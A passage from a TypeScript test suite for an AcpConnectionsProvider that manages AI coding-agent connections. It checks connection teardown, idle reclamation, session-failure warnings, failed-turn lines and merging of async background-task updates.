    // and the idle sweep skips viewers, so leaving one would leak its stream.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })
})

// The provider unmounting under a live page (the whole workspace tree swapped
// out — the i18n boot gate does it while a new locale's messages load) is no
// more a request to stop work than a closed tab is: a busy owner is left to the
// sweeps, an idle one is still reclaimed at once.
//
// Desktop firehose path only: that is where an owner is routed through the
// reverse map the cleanup walks. The web attach path never routes one there,
// so its provider unmount detaches streams and disconnects nothing.
describe("AcpConnectionsProvider unmount teardown (desktop)", () => {
  beforeEach(() => {
    h.eventStreamValue = null
    h.subscribe.mockClear()
  })

  async function connectOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const emit = (envelope: EventEnvelope) => {
      emitDesktopEnvelope(envelope)
    }
    emit({
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(h.store!.getConnection(TAB)?.status).toBe("connected")
    return { emit, unmount: view.unmount }
  }

  it("leaves a mid-turn owner running", async () => {
    const { emit, unmount } = await connectOwner()
    emit({
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    unmount()

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("leaves an owner with a running async task alive", async () => {
    const { emit, unmount } = await connectOwner()
    emit({
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "bash_1",
        spawned: true,
        name: "tail the dev server log",
        task_type: "shell",
        can_stop: true,
      },
    })

    unmount()

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("still reclaims an idle owner", async () => {
    const { unmount } = await connectOwner()

    unmount()

    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      origin: "provider_unmount",
    })
  })
})

// A view claims the active key while it is the one on screen, and has to give
// the claim back once it is gone for good. A stale active key is touched by the
// keepalive and skipped by the idle sweep, so the busy owner a closed view left
// running would never be reclaimed, even after its work settled.
describe("AcpConnectionsProvider active key across a view's lifetime", () => {
  function Pane({
    contextKey,
    workingDir,
  }: {
    contextKey: string
    workingDir?: string
  }) {
    useConnectionLifecycle({
      contextKey,
      agentType: "claude_code",
      isActive: true,
      workingDir,
      sessionId: "sess-1",
      conversationId: 42,
    })
    return null
  }

  function tree(
    panes: { contextKey: string; workingDir?: string; mount?: string }[]
  ) {
    return (
      <AcpConnectionsProvider>
        <TaskProvider>
          <Probe />
          {panes.map(({ mount, ...pane }) => (
            <Pane key={mount ?? pane.contextKey} {...pane} />
          ))}
        </TaskProvider>
      </AcpConnectionsProvider>
    )
  }

  it("reclaims the busy owner a closed view left running once its work settles", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: {
          task_id: "call_bg_1",
          spawned: true,
          name: "npm run dev",
          task_type: "shell",
          can_stop: true,
        },
      })
      expect(h.store!.getActiveKey()).toBe(TAB)

      // The tab closes while the terminal runs: the agent is kept, not killed.
      view.rerender(tree([]))
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: { task_id: "call_bg_1", spawned: false, state: "completed" },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("keeps a closed view's parent until its delegated sub-agent reports back", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "delegation_child_running",
        child_connection_id: "child-conn",
        running: true,
      })

      view.rerender(tree([]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "delegation_child_running",
        child_connection_id: "child-conn",
        running: false,
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("leaves a successor's claim alone when an earlier view goes away", async () => {
    const SECOND = "conv-1-claude_code-43"
    const view = render(tree([{ contextKey: TAB }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB }, { contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([{ contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBeNull()
  })

  // The desktop/mobile layout swap remounts every view in one commit without
  // moving any, so it is not a transient unmount: the departing view releases,
  // and the arriving view for the same key claims it again after that.
  it("ends with the key claimed when a view is remounted in one commit", async () => {
    const view = render(tree([{ contextKey: TAB, mount: "desktop" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB, mount: "mobile" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)
  })
})

// AIR typed session failures: retry warnings must settle ONLY at a clean
// `end_turn` — a cancelled/failed exit did not recover, and a failed turn's
// terminal failure arrives as a `session_failure` event emitted just before
// its `turn_complete` (the record rides the prompt RESPONSE `_meta`; both
// adapters disguise that response as `end_turn`). Settling on any
// leave-prompting transition painted a still-dead connection as a recovered
// warning (2026-08-15 field report).
describe("AcpConnectionsProvider AIR session-failure lifecycle", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function failure(
    id: string,
    revision: number,
    severity: string,
    title: string
  ) {
    return {
      id,
      revision,
      category: "connection",
      severity,
      title,
      actions: ["new_session"],
    }
  }

  it("escalates the response-borne terminal error instead of settling it at the disguised end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        5,
        "warning",
        "Reconnecting to Claude, attempt 5 of 5."
      ),
    })
    // The terminal record rides the prompt response; the backend emits it
    // BEFORE turn_complete as a same-id higher-revision error escalation.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        6,
        "error",
        "The connection to Claude was lost."
      ),
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })

    const failures = h.store!.getConnection(TAB)?.sessionFailures
    expect(failures).toHaveLength(1)
    expect(failures?.[0]).toMatchObject({
      id: "t1:error",
      revision: 6,
      severity: "error",
      resolved: false,
    })
  })

  it("tells the OS the disguised end_turn failed, instead of 'finished responding'", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "error",
        "The connection to Claude was lost."
      ),
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: true,
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      { agent: "Claude Code", message: "The connection to Claude was lost." },
    ])
  })

  it("dings an admitted end_turn and stays quiet when a later one is refused", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    h.playEventSound.mockClear()
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: true,
    })
    expect(h.playEventSound).toHaveBeenCalledWith(
      expect.objectContaining({ type: "turn_complete", seq: 2 })
    )
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )

    h.playEventSound.mockClear()
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: true,
    })
    expect(h.playEventSound).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: "turn_complete" })
    )
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.status).not.toBe("prompting")
  })

  it("does not notify an end_turn whose session id does not match", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    h.playEventSound.mockClear()
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "other-session",
      stop_reason: "end_turn",
      mark_awaiting_reply: true,
    })
    expect(h.playEventSound).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: "turn_complete" })
    )
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
  })

  it("does not settle warnings when a refused end_turn shares the frame", async () => {
    const handlers = await connectOwner()
    const advisory = {
      id: "adv-1",
      revision: 1,
      category: "unknown" as const,
      severity: "warning" as const,
      title: "Model fallback",
      actions: [] as string[],
    }
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: advisory,
    })
    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    h.toastWarning.mockClear()
    h.notifyDesktop.mockClear()
    h.playEventSound.mockClear()
    __setHoldIngestorFlushForTests(true)
    try {
      act(() => {
        handlers.onEvent({
          seq: 2,
          connection_id: "spawned-conn",
          type: "turn_complete",
          session_id: "sess-1",
          stop_reason: "end_turn",
          mark_awaiting_reply: false,
        } as EventEnvelope)
        handlers.onEvent({
          seq: 3,
          connection_id: "spawned-conn",
          type: "session_failure",
          record: { ...advisory, revision: 2 },
        } as EventEnvelope)
      })
      expect(h.toastWarning).not.toHaveBeenCalled()
      act(() => {
        h.runAnimationFrame()
      })
    } finally {
      __setHoldIngestorFlushForTests(false)
    }
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    expect(h.playEventSound).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: "turn_complete" })
    )
    // Same wording at a higher revision is not news unless the shadow was
    // marked resolved by the refused completion.
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.sessionFailures[0]).toMatchObject({
      id: "adv-1",
      revision: 2,
      resolved: false,
    })
  })

  it("notifies from the reverse-map row when another row shares connectionId", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("spawned-conn")
    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x")
    })
    act(() => {
      emitDesktopEnvelope({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_failure",
        record: {
          id: "adv-1",
          revision: 5,
          category: "unknown",
          severity: "warning",
          title: "stale watermark",
          actions: [],
        },
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures[0]).toMatchObject({
      revision: 5,
      title: "stale watermark",
    })

    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "spawned-conn",
        parentConnectionId: "parent-conn",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
      })
    })
    expect(h.store!.getConnection("spawned-conn")?.sessionFailures).toEqual([])
    h.toastWarning.mockClear()

    act(() => {
      emitDesktopEnvelope({
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_failure",
        record: {
          id: "adv-1",
          revision: 1,
          category: "unknown",
          severity: "warning",
          title: "live surface",
          actions: [],
        },
      } as EventEnvelope)
    })

    expect(
      h.store!.getConnection("spawned-conn")?.sessionFailures[0]
    ).toMatchObject({ revision: 1, title: "live surface", resolved: false })
    expect(h.store!.getConnection(TAB)?.sessionFailures[0]).toMatchObject({
      revision: 5,
      title: "stale watermark",
    })
    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    expect(h.toastWarning).toHaveBeenCalledWith(
      expect.stringContaining("live surface"),
      expect.anything()
    )
  })

  // codex-acp 2.14 rejects the prompt (-32003) with the record in the
  // error's data: the backend sends the record, no `error`, then `rejected`.
  it("tells the OS a rejected turn its record reported failed", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: {
        ...failure(
          "t1:error",
          1,
          "error",
          "Your API project has reached its spend limit."
        ),
        category: "limit",
        actions: [],
      },
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      {
        agent: "Claude Code",
        message: "Your API project has reached its spend limit.",
      },
    ])
  })

  // A rejection without a record told the OS through its own `error`.
  it("adds nothing at a rejected turn with no record", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
    })

    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies 'finished' for a clean turn only — never for a cancelled one", async () => {
    const handlers = await connectOwner()
    const turn = (seq: number, stop_reason: string) => {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: seq + 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason,
        mark_awaiting_reply: stop_reason === "end_turn",
      })
    }
    h.notifyDesktop.mockClear()
    turn(1, "cancelled")
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    turn(3, "end_turn")
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )
  })

  it("keeps warnings active across a cancelled exit and settles them only on a clean end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "warning",
        "Reconnecting to Claude, attempt 1 of 5."
      ),
    })
    // Cancelled exit: not recovery — the amber strip must survive it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
      mark_awaiting_reply: false,
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: false,
    })

    // A later clean turn end is the recovery evidence that settles it.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: true,
    })
  })

  // Issue #496: with `end_turn` as the only mid-flight settle point, a long
  // turn that reconnected N times stacked N permanent amber strips under the
  // composer. Turn PROGRESS settles the incident — codex's own
  // `completeRetryIncidentOnTurnProgress`.
  it("settles retry incidents as soon as the turn produces output again", async () => {
    const handlers = await connectOwner()
    const categorized = (id: string, category: string, severity: string) => ({
      id,
      revision: 1,
      category,
      severity,
      title: `${id} title`,
      actions: [],
    })
    const failuresNow = () => {
      const table = h.store!.getConnection(TAB)?.sessionFailures ?? []
      return Object.fromEntries(table.map((f) => [f.id, f.resolved]))
    }

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    for (const [i, rec] of [
      categorized("i1", "connection", "warning"),
      categorized("i2", "service", "warning"),
      // Informational, not an incident: codex config/skill-budget notices and
      // claude advisories both land on category "unknown". Progress must leave
      // them readable.
      categorized("notice", "unknown", "warning"),
      categorized("err", "connection", "error"),
    ].entries()) {
      emitAcpEvent(handlers, {
        seq: 2 + i,
        connection_id: "spawned-conn",
        type: "session_failure",
        record: rec,
      })
    }
    expect(failuresNow()).toEqual({
      i1: false,
      i2: false,
      notice: false,
      err: false,
    })

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "back online",
    })
    expect(failuresNow()).toEqual({
      i1: true,
      i2: true,
      notice: false,
      err: false,
    })

    // A local tool call ADVANCING proves nothing about the upstream, so
    // `tool_call_update` deliberately does not settle.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: categorized("i3", "limit", "warning"),
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "call_1",
      title: "Bash",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    expect(failuresNow().i3).toBe(false)

    // A NEW tool call is model output, so it does.
    emitAcpEvent(handlers, {
      seq: 9,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_2",
      title: "Read",
      kind: "read",
      status: "pending",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    expect(failuresNow().i3).toBe(true)

    // The notice still waits for the clean boundary; the error outlives it.
    emitAcpEvent(handlers, {
      seq: 10,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    expect(failuresNow()).toMatchObject({ notice: true, err: false })
  })
})

// AIR async tasks: Claude's background shells / workflows / monitors. The wire
// carries PARTIAL deltas keyed by task id, so the reducer owns a merge that has
// to match `SessionState::apply_event` — including its refusal to invent a row
// for a task it never saw announced.
// A failed turn closes on one muted line in the transcript, live as on reload
// (where the parsers read the agent's own record of the failure). Live, it is
// a `turn_error` block the reducer appends to the turn's message: the
// adapter's terminal record, a prompt the agent rejected, or codeg's verdict
// that the turn failed — never a turn that merely ended early with output.
describe("AcpConnectionsProvider failed-turn line", () => {
  async function promptingOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    return handlers
  }

  function failureRecord(revision: number, severity: string, title: string) {
    return {
      id: "t1:error",
      revision,
      category: "service",
      severity,
      title,
      actions: ["retry"],
    }
  }

  function lineOf(): unknown {
    return h
      .store!.getConnection(TAB)
      ?.liveMessage?.content.filter((block) => block.type === "turn_error")
  }

  it("closes the turn on the adapter's terminal record, not on its retries", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "warning", "Reconnecting… 1/5"),
    })
    expect(lineOf()).toEqual([])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(
        2,
        "error",
        "API Error: 503 No available accounts."
      ),
    })
    expect(lineOf()).toEqual([
      {
        type: "turn_error",
        message: "API Error: 503 No available accounts.",
        fromAgent: true,
      },
    ])
    const content = h.store!.getConnection(TAB)!.liveMessage!.content
    expect(content[content.length - 1]?.type).toBe("turn_error")
  })

  it("lands text still queued for the stream before the line", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "looking",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "API Error: 503"),
    })
    expect(h.store!.getConnection(TAB)!.liveMessage!.content).toEqual([
      { type: "text", text: "looking" },
      { type: "turn_error", message: "API Error: 503", fromAgent: true },
    ])
  })

  it("keeps the agent's own words over codeg's verdict, whichever comes first", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "ended the turn without producing any response.",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      terminal: false,
    })
    // codeg's verdict, in its localized wording (this harness's `t` echoes
    // the key).
    expect(lineOf()).toEqual([
      {
        type: "turn_error",
        message: "backendErrors.turnFailedEmpty(agent=Claude Code)",
        fromAgent: false,
      },
    ])

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "Upstream exploded"),
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "error",
      message: "needs you to sign in again.",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      terminal: false,
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: "Upstream exploded", fromAgent: true },
    ])
  })

  // codex-acp 2.7.0 (#767) tells a hook that blocked the prompt as a warning
  // notice, and the turn then ends with no reply. codeg's verdict restates
  // that notice (`turn_failed_empty_hook`, its text as the message): the
  // line is the agent's account, and the one notification is the notice's,
  // taken over by the verdict rather than told a second time.
  it("closes an empty turn a hook stopped on the agent's words, in one notification", async () => {
    const handlers = await promptingOwner()
    h.toastWarning.mockClear()
    h.toastError.mockClear()
    h.recordAlert.mockClear()
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "warning",
        title: "UserPromptSubmit hook blocked the prompt",
        description: "blocked by probe policy",
      },
    })
    const noticeKey =
      "acp-notice:spawned-conn:warning:UserPromptSubmit hook blocked the prompt"
    expect(h.toastWarning).toHaveBeenCalledWith(
      "noticeTitle(agent=Claude Code,title=UserPromptSubmit hook blocked the prompt)",
      expect.objectContaining({ id: noticeKey })
    )

    const agentWords =
      "UserPromptSubmit hook blocked the prompt: blocked by probe policy"
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: agentWords,
      agent_type: "codex",
      code: "turn_failed_empty_hook",
      terminal: false,
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: agentWords, fromAgent: true },
    ])
    // The session's standing error is the localized line alone.
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedEmptyHook(agent=Claude Code)"
    )
    // Same key: the warning's toast and list entry become the error.
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyHook(agent=Claude Code)",
      expect.objectContaining({ id: noticeKey, description: agentWords })
    )
    const keys = h.recordAlert.mock.calls.map(([alert]) => alert.key)
    expect(new Set(keys)).toEqual(new Set([noticeKey]))
    // The OS notification never carries the agent's (the hook's) words.
    expect(JSON.stringify(h.notifyDesktop.mock.calls)).not.toContain(
      "blocked by probe policy"
    )
  })

  it("leaves a notice that did not explain the empty turn alone", async () => {
    const handlers = await promptingOwner()
    h.toastError.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Fast mode turned off" },
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "PreToolUse hook blocked the tool call",
      agent_type: "codex",
      code: "turn_failed_empty_hook",
      terminal: false,
    })
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyHook(agent=Claude Code)",
      expect.objectContaining({
        id: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      })
    )
  })

  it("reads a rejected prompt's own message, without the backend's prefix", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "ACP protocol error: API key expired.",
      agent_type: "cline",
      code: null,
      terminal: false,
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: "API key expired.", fromAgent: true },
    ])
  })

  it("adds nothing for a turn that ended early with output", async () => {
    const handlers = await promptingOwner()
    for (const [seq, code] of [
      [2, "turn_failed_refusal"],
      [3, "turn_failed_max_tokens"],
      [4, "turn_failed_max_turn_requests"],
    ] as const) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "error",
        message: "ended early",
        agent_type: "claude_code",
        code,
        terminal: false,
      })
    }
    expect(lineOf()).toEqual([])
  })

  it("adds nothing outside a turn", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    const before = h.store!.getConnection(TAB)!.liveMessage
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "Session-scoped failure"),
    })
    expect(h.store!.getConnection(TAB)!.liveMessage).toBe(before)
  })
})

describe("AcpConnectionsProvider AIR async tasks", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("merges partial deltas into one row and refuses to create from a progress tick", async () => {
    const handlers = await connectOwner()
    // Progress for an unannounced task: its identity frame was missed, so a
    // placeholder row would be worse than none.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "ghost", spawned: false, state: "running" },
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(0)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: true,
        name: "pnpm test",
        task_type: "shell",
        description: "pnpm test --watch",
        show_in_transcript: true,
        can_stop: true,
      },
    })
    // Absent fields must leave the announced identity alone.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: false,
        last_tool_name: "Bash",
        output_file_path: "/tmp/tasks/t1.output",
      },
    })

    const tasks = h.store!.getConnection(TAB)?.asyncTasks ?? []
    expect(tasks).toHaveLength(1)
    expect(tasks[0]).toMatchObject({
      task_id: "t1",
      name: "pnpm test",
      task_type: "shell",
      state: "running",
      last_tool_name: "Bash",
      output_file_path: "/tmp/tasks/t1.output",
    })

    // Settled rows are RETAINED — the adapter revises a finished task (a late
    // output path, or correcting a best-effort `stopped` into the real
    // outcome), and an evicted row would come back nameless.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "t1", spawned: false, state: "completed" },
    })
